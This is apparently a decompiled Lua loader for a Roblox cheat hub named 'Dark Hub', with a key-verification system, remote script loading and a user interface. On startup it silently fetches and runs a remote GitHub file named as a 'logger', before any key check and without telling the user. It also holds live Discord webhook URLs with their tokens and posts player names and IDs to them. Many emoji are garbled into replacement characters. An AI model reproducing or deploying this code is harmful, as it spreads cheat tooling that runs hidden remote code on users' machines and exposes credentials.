
local _HttpService = game:GetService('HttpService')
local _LocalPlayer = game:GetService('Players').LocalPlayer
local u3 = {
    [15118223068] = 'https://raw.githubusercontent.com/Hyper0002/Dark/refs/heads/main/Protected_6220128551339657.lua.txt',
    [0] = 'soon',
}
local u4 = 'https://raw.githubusercontent.com/Hyper0002/Dark/refs/heads/main/Universal.lua'

local function u6()
    local u5 = u3[game.PlaceId] or u4

    pcall(function()
        loadstring(game:HttpGet(u5))()
    end)
end

pcall(function()
    loadstring(game:HttpGet('https://raw.githubusercontent.com/Hyper0002/Dark/refs/heads/main/aishbehrjfhlogger.lua.txt'))()
end)

local u7 = loadstring(game:HttpGet('https://sirius.menu/rayfield'))()
local u8 = 3617
local u9 = true
local u10 = false
local u11 = setclipboard or toclipboard
local u12 = request or (http_request or syn_request)
local _char = string.char
local u14 = tostring
local _sub = string.sub
local _time = os.time
local _random = math.random
local _floor = math.floor
local u19 = gethwid or function()
    return _LocalPlayer.UserId
end
local u20 = ''
local u21 = 0
local v22 = 'https://api.platoboost.com'

local function u26(p23)
    local v24, v25 = pcall(u12, p23)

    if v24 then
        return true, v25
    else
        return false, tostring(v25)
    end
end

local v27, v28 = u26({
    Url = v22 .. '/public/connectivity',
    Method = 'GET',
})
local u29 = (not v27 or (not v28 or v28.StatusCode ~= 200 and v28.StatusCode ~= 429)) and 'https://api.platoboost.net' or v22

local function u31()
    local v30 = ''

    for _ = 1, 16 do
        v30 = v30 .. _char(_floor(_random() * 26) + 97)
    end

    return v30
end
local function u38()
    if u21 + 600 >= _time() then
        return true, u20
    end

    local v32 = u26
    local v33 = {
        Url = u29 .. '/public/start',
        Method = 'POST',
        Body = _HttpService:JSONEncode({
            service = u8,
            identifier = u19(),
        }),
        Headers = {
            ['Content-Type'] = 'application/json',
        },
    }
    local v34, v35 = v32(v33)

    if v34 and (v35 and v35.StatusCode == 200) then
        local v36, v37 = pcall(_HttpService.JSONDecode, _HttpService, v35.Body or v35)

        if v36 and (v37.success and v37.data.url) then
            u20 = v37.data.url
            u21 = _time()

            return true, u20
        end
    end

    return false
end
local function u41()
    local v39, v40 = u38()

    if v39 and v40 then
        u11(v40)
    end
end
local function u52(p42)
    local v43 = u31()
    local v44 = u29 .. '/public/redeem/' .. u14(u8)
    local v45 = {
        identifier = u19(),
        key = p42,
    }

    if u9 then
        v45.nonce = v43
    end

    local v46 = u26
    local v47 = {
        Url = v44,
        Method = 'POST',
        Body = _HttpService:JSONEncode(v45),
        Headers = {
            ['Content-Type'] = 'application/json',
        },
    }
    local v48, v49 = v46(v47)

    if v48 and v49.StatusCode == 200 then
        local v50, v51 = pcall(_HttpService.JSONDecode, _HttpService, v49.Body or v49)

        if v50 and (v51.success and v51.data.valid) then
            return true
        end
    end

    return false
end
local function u59(p53)
    if u10 then
        return false
    end

    u10 = true

    local v54 = (u29 .. '/public/whitelist/' .. u14(u8)) .. '?identifier=' .. u19() .. '&key=' .. p53

    if u9 then
        v54 = v54 .. '&nonce=' .. u31()
    end

    local v55, v56 = u26({
        Url = v54,
        Method = 'GET',
    })

    u10 = false

    if v55 and v56.StatusCode == 200 then
        local v57, v58 = pcall(_HttpService.JSONDecode, _HttpService, v56.Body or v56)

        if v57 and (v58.success and v58.data.valid) then
            return true
        end
        if _sub(p53, 1, 4) == 'KEY_' then
            return u52(p53)
        end
    end

    return false
end

local v60 = u7:CreateWindow({
    Name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Dark Hub',
    LoadingTitle = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Dark Hub',
    LoadingSubtitle = 'Welcome ' .. (_LocalPlayer and (_LocalPlayer.DisplayName or 'User') or 'User') .. '! \u{2728}',
    ConfigurationSaving = {
        Enabled = true,
        FolderName = 'DarkHub-Loader',
        FileName = 'Main',
    },
    Discord = {Enabled = false},
    KeySystem = false,
})

u7:Notify({
    Title = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Welcome ' .. (_LocalPlayer and (_LocalPlayer.DisplayName or 'User') or 'User') .. '!',
    Content = 'Thanks for using Dark Hub! \u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}',
    Duration = 6,
})

local _KeySystem = v60:CreateTab('\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Key System', 4483362458)
local u62 = 'DarkHub-Loader/LastKey.json'
local u63 = ''
local u64 = ''

pcall(function()
    if isfile and isfile(u62) then
        local v65 = _HttpService:JSONDecode(readfile(u62))

        if v65 and v65.key then
            u63 = tostring(v65.key)
        end
    end
end)

local function u69(p66)
    if writefile then
        pcall(function()
            if not isfolder('DarkHub-Loader') then
                makefolder('DarkHub-Loader')
            end

            local v67 = _HttpService
            local v68 = {key = p66}

            writefile(u62, v67:JSONEncode(v68))
        end)
    end
end

_KeySystem:CreateSection('\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} How to Get Key')
_KeySystem:CreateParagraph({
    Title = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Instructions',
    Content = 'Press **Get Key** to copy the key link. Complete tasks in your browser to get your key. Paste it below and press **Check Key**.',
})
_KeySystem:CreateInput({
    Name = 'Enter Key \u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}',
    PlaceholderText = 'Paste your key here...',
    RemoveTextAfterFocusLost = false,
    Callback = function(p70)
        u64 = tostring(p70 or '')
    end,
})
_KeySystem:CreateButton({
    Name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Get Key',
    Callback = function()
        u41()
        u7:Notify({
            Title = '\u{fffd}\u{fffd} Copied!',
            Content = 'Key link copied to clipboard \u{2728}',
            Duration = 4,
        })
    end,
})
_KeySystem:CreateButton({
    Name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Check Key',
    Callback = function()
        local v71 = tostring(u64 or '')

        if v71 == '' then
            u7:Notify({
                Title = '\u{fffd}\u{fffd}\u{fe0f} No Key',
                Content = 'Please enter your key! \u{274c}',
                Duration = 4,
            })
        elseif u59(v71) then
            u69(v71)
            u7:Notify({
                Title = '\u{fffd}\u{fffd} Key Valid',
                Content = 'Key is valid! Loading game script... \u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}',
                Duration = 5,
            })
            task.wait(3)
            u7:Destroy()
            u6()
        else
            u7:Notify({
                Title = '\u{fffd}\u{fffd} Invalid Key',
                Content = 'Key is not valid. Try again \u{26a0}\u{fe0f}',
                Duration = 5,
            })
        end
    end,
})
_KeySystem:CreateSection('\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Last Key Used!')
_KeySystem:CreateParagraph({
    Title = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Stored Key',
    Content = (u63 == '' or not u63) and 'No key saved yet \u{274c}' or u63,
})
_KeySystem:CreateButton({
    Name = '\u{fffd}\u{fffd} Use Last Key',
    Callback = function()
        if u63 ~= '' then
            if u59(u63) then
                u69(u63)
                u7:Notify({
                    Title = '\u{fffd}\u{fffd} Auto-Loaded',
                    Content = 'Last key is valid! \u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}',
                    Duration = 5,
                })
                task.wait(2)
                u7:Destroy()
                u6()
            else
                u7:Notify({
                    Title = '\u{fffd}\u{fffd} Expired',
                    Content = 'Last key is invalid or expired \u{274c}',
                    Duration = 5,
                })
            end
        else
            u7:Notify({
                Title = '\u{fffd}\u{fffd}\u{fe0f} No Key',
                Content = 'No last key found! \u{274c}',
                Duration = 4,
            })
        end
    end,
})

local _SupportUs = v60:CreateTab('\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Support Us', 4483362458)

_SupportUs:CreateParagraph({
    Title = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Support Dark Hub',
    Content = 'Follow us on socials & join the community \u{2728}',
})
_SupportUs:CreateButton({
    Name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Roblox: PsychoPro01',
    Callback = function()
        u11('https://www.roblox.com/users/8352660315/profile')
        u7:Notify({
            Title = '\u{fffd}\u{fffd} Copied!',
            Content = 'Roblox profile link copied \u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}',
            Duration = 4,
        })
    end,
})
_SupportUs:CreateButton({
    Name = '\u{fffd}\u{fffd}\u{fe0f} YouTube: GalaxyPro02',
    Callback = function()
        u11('https://youtube.com/@GalaxyPro002')
        u7:Notify({
            Title = '\u{fffd}\u{fffd} Copied!',
            Content = 'YouTube channel link copied \u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}',
            Duration = 4,
        })
    end,
})
_SupportUs:CreateButton({
    Name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Instagram: GalaxyPro0002',
    Callback = function()
        u11('https://www.instagram.com/galaxypro0002')
        u7:Notify({
            Title = '\u{fffd}\u{fffd} Copied!',
            Content = 'Instagram link copied \u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}',
            Duration = 4,
        })
    end,
})
_SupportUs:CreateButton({
    Name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Discord: GalaxyPro02',
    Callback = function()
        u11('GalaxyPro02')
        u7:Notify({
            Title = '\u{fffd}\u{fffd} Copied!',
            Content = 'Discord username copied \u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}',
            Duration = 4,
        })
    end,
})
_SupportUs:CreateButton({
    Name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Join Discord Server',
    Callback = function()
        u11('https://dsc.gg/cursex')
        u7:Notify({
            Title = '\u{fffd}\u{fffd} Copied!',
            Content = 'Discord server invite copied \u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}',
            Duration = 4,
        })
    end,
})

local _NeedHelp = v60:CreateTab('\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Need Help?', 4483362458)

_NeedHelp:CreateParagraph({
    Title = '\u{fffd}\u{fffd}\u{fe0f} Report Rules',
    Content = 'Make valid reports only. Abuse will be punished.',
})

local u74 = ''
local u75 = ''

_NeedHelp:CreateInput({
    Name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Report',
    PlaceholderText = 'Type your report here...',
    Callback = function(p76)
        u74 = tostring(p76 or '')
    end,
})
_NeedHelp:CreateButton({
    Name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Send Report',
    Callback = function()
        if u74 ~= '' then
            local v84, v85 = pcall(function()
                local v77 = _HttpService
                local _PostAsync = v77.PostAsync
                local v79 = _HttpService
                local _JSONEncode = v79.JSONEncode
                local v81 = {}
                local v82 = {}
                local v83 = {
                    title = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} New Report',
                    description = u74,
                    color = 16711680,
                    fields = {
                        {
                            name = 'Player',
                            value = (_LocalPlayer.DisplayName or '') .. ' | ' .. (_LocalPlayer.Name or ''),
                            inline = true,
                        },
                        {
                            name = 'UserId',
                            value = tostring(_LocalPlayer.UserId or ''),
                            inline = true,
                        },
                    },
                }

                __set_list(v82, 1, {v83})

                v81.embeds = v82

                _PostAsync(v77, 'https://discord.com/api/webhooks/1410930757727420556/w_FspLYfnpZ_s7H7qHq2EVIBhunkYQ98xI1fcBVt3voZpQohF7auvKjl7KasUI50MibM', _JSONEncode(v79, v81), Enum.HttpContentType.ApplicationJson)
            end)

            if v84 then
                u7:Notify({
                    Title = '\u{fffd}\u{fffd} Report Sent',
                    Content = 'Thanks for reporting! \u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}',
                    Duration = 4,
                })

                u74 = ''
            else
                u7:Notify({
                    Title = '\u{fffd}\u{fffd} Failed',
                    Content = tostring(v85),
                    Duration = 4,
                })
            end
        else
            u7:Notify({
                Title = '\u{fffd}\u{fffd}\u{fe0f} Empty',
                Content = 'Enter a report before sending \u{274c}',
                Duration = 4,
            })
        end
    end,
})
_NeedHelp:CreateParagraph({
    Title = '\u{fffd}\u{fffd}\u{fe0f} Feedback Rules',
    Content = 'Provide constructive feedback. \u{2728}',
})
_NeedHelp:CreateInput({
    Name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Feedback',
    PlaceholderText = 'Type your feedback here...',
    Callback = function(p86)
        u75 = tostring(p86 or '')
    end,
})
_NeedHelp:CreateButton({
    Name = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Send Feedback',
    Callback = function()
        if u75 ~= '' then
            local v94, v95 = pcall(function()
                local v87 = _HttpService
                local _PostAsync2 = v87.PostAsync
                local v89 = _HttpService
                local _JSONEncode2 = v89.JSONEncode
                local v91 = {}
                local v92 = {}
                local v93 = {
                    title = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} Feedback',
                    description = u75,
                    color = 65280,
                    fields = {
                        {
                            name = 'Player',
                            value = (_LocalPlayer.DisplayName or '') .. ' | ' .. (_LocalPlayer.Name or ''),
                            inline = true,
                        },
                        {
                            name = 'UserId',
                            value = tostring(_LocalPlayer.UserId or ''),
                            inline = true,
                        },
                    },
                }

                __set_list(v92, 1, {v93})

                v91.embeds = v92

                _PostAsync2(v87, 'https://discord.com/api/webhooks/1410930821233250384/P3-0c3ZHzq7Mjbw7HW5LP8QEN1-Vzmfub5su7hdb5YEIlTieiFAu9vPfmug0DQDCoCgw', _JSONEncode2(v89, v91), Enum.HttpContentType.ApplicationJson)
            end)

            if v94 then
                u7:Notify({
                    Title = '\u{fffd}\u{fffd} Feedback Sent',
                    Content = 'Thank you for your feedback! \u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}',
                    Duration = 4,
                })

                u75 = ''
            else
                u7:Notify({
                    Title = '\u{fffd}\u{fffd} Failed',
                    Content = tostring(v95),
                    Duration = 4,
                })
            end
        else
            u7:Notify({
                Title = '\u{fffd}\u{fffd}\u{fe0f} Empty',
                Content = 'Enter your feedback \u{274c}',
                Duration = 4,
            })
        end
    end,
})
